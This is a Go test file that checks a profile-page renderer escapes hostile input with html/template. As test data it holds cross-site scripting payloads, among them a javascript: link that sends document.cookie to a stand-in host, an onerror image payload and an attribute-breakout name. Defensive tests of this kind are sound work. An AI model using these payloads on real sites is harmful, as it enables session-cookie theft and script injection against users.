package escapecontexts

import (
	"strings"
	"testing"
)

func pageOf(t *testing.T, p Profile) string {
	t.Helper()
	var b strings.Builder
	if err := Render(&b, p); err != nil {
		t.Fatalf("Render: %v", err)
	}
	return b.String()
}

func TestRenderPlain(t *testing.T) {
	got := pageOf(t, Profile{Name: "Ada", Website: "https://example.com/ada", Bio: "Writes compilers."})
	for _, want := range []string{`<h1 title="Ada">Ada</h1>`, `href="https://example.com/ada"`, `<p>Writes compilers.</p>`} {
		if !strings.Contains(got, want) {
			t.Errorf("profile page lacks %s:\n%s", want, got)
		}
	}
}

func TestRenderHostile(t *testing.T) {
	got := pageOf(t, Profile{
		Name:    `Mallory" onmouseover="alert(1)`,
		Website: "javascript:fetch('//evil.invalid?c='+document.cookie)",
		Bio:     `<img src=x onerror="alert(document.cookie)">` + "\n<script>alert(1)</script>",
	})
	if strings.Contains(got, "javascript:") {
		t.Errorf("the website link runs script when clicked:\n%s\na template.URL is trusted, so html/template does not check its scheme", got)
	}
	if strings.Contains(got, "<img") || strings.Contains(got, "<script") {
		t.Errorf("the bio was written as raw HTML:\n%s\na template.HTML is trusted, so html/template does not escape it", got)
	}
	if strings.Contains(got, `" onmouseover=`) {
		t.Errorf("the name broke out of the title attribute:\n%s", got)
	}
	if n := strings.Count(got, "<br>"); n != 1 {
		t.Errorf("a hostile bio of two lines has %d <br>, want 1:\n%s", n, got)
	}
	if !strings.Contains(got, "&lt;img") {
		t.Errorf("the page does not show the tag that the user typed, want it as text, not removed:\n%s", got)
	}
	if !strings.Contains(got, `href="#ZgotmplZ"`) {
		t.Errorf("want the unsafe URL replaced with #ZgotmplZ, got:\n%s", got)
	}
}

func TestRenderWebsiteSpellings(t *testing.T) {
	for _, website := range []string{"JavaScript:alert(1)", " javascript:alert(1)"} {
		if got := pageOf(t, Profile{Name: "Mallory", Website: website}); !strings.Contains(got, `href="#ZgotmplZ"`) {
			t.Errorf("the website %q runs script when clicked, want #ZgotmplZ in its place:\n%s\na browser accepts more spellings than a list of your own will have", website, got)
		}
	}
}

func TestRenderTypedBreak(t *testing.T) {
	got := pageOf(t, Profile{Name: "Ada", Bio: "I like <br> tags"})
	if want := "<p>I like &lt;br&gt; tags</p>"; !strings.Contains(got, want) {
		t.Errorf("profile page lacks %s:\n%s\nthe user typed this <br>, so it is text and not a line break", want, got)
	}
}

func TestRenderBioLines(t *testing.T) {
	got := pageOf(t, Profile{Name: "Ada", Bio: "Writes compilers.\nLikes R&D and x < y."})
	if want := "<p>Writes compilers.<br>Likes R&amp;D and x &lt; y.</p>"; !strings.Contains(got, want) {
		t.Errorf("profile page lacks %s:\n%s\nthe line break belongs to the page, and everything else to the user", want, got)
	}
}
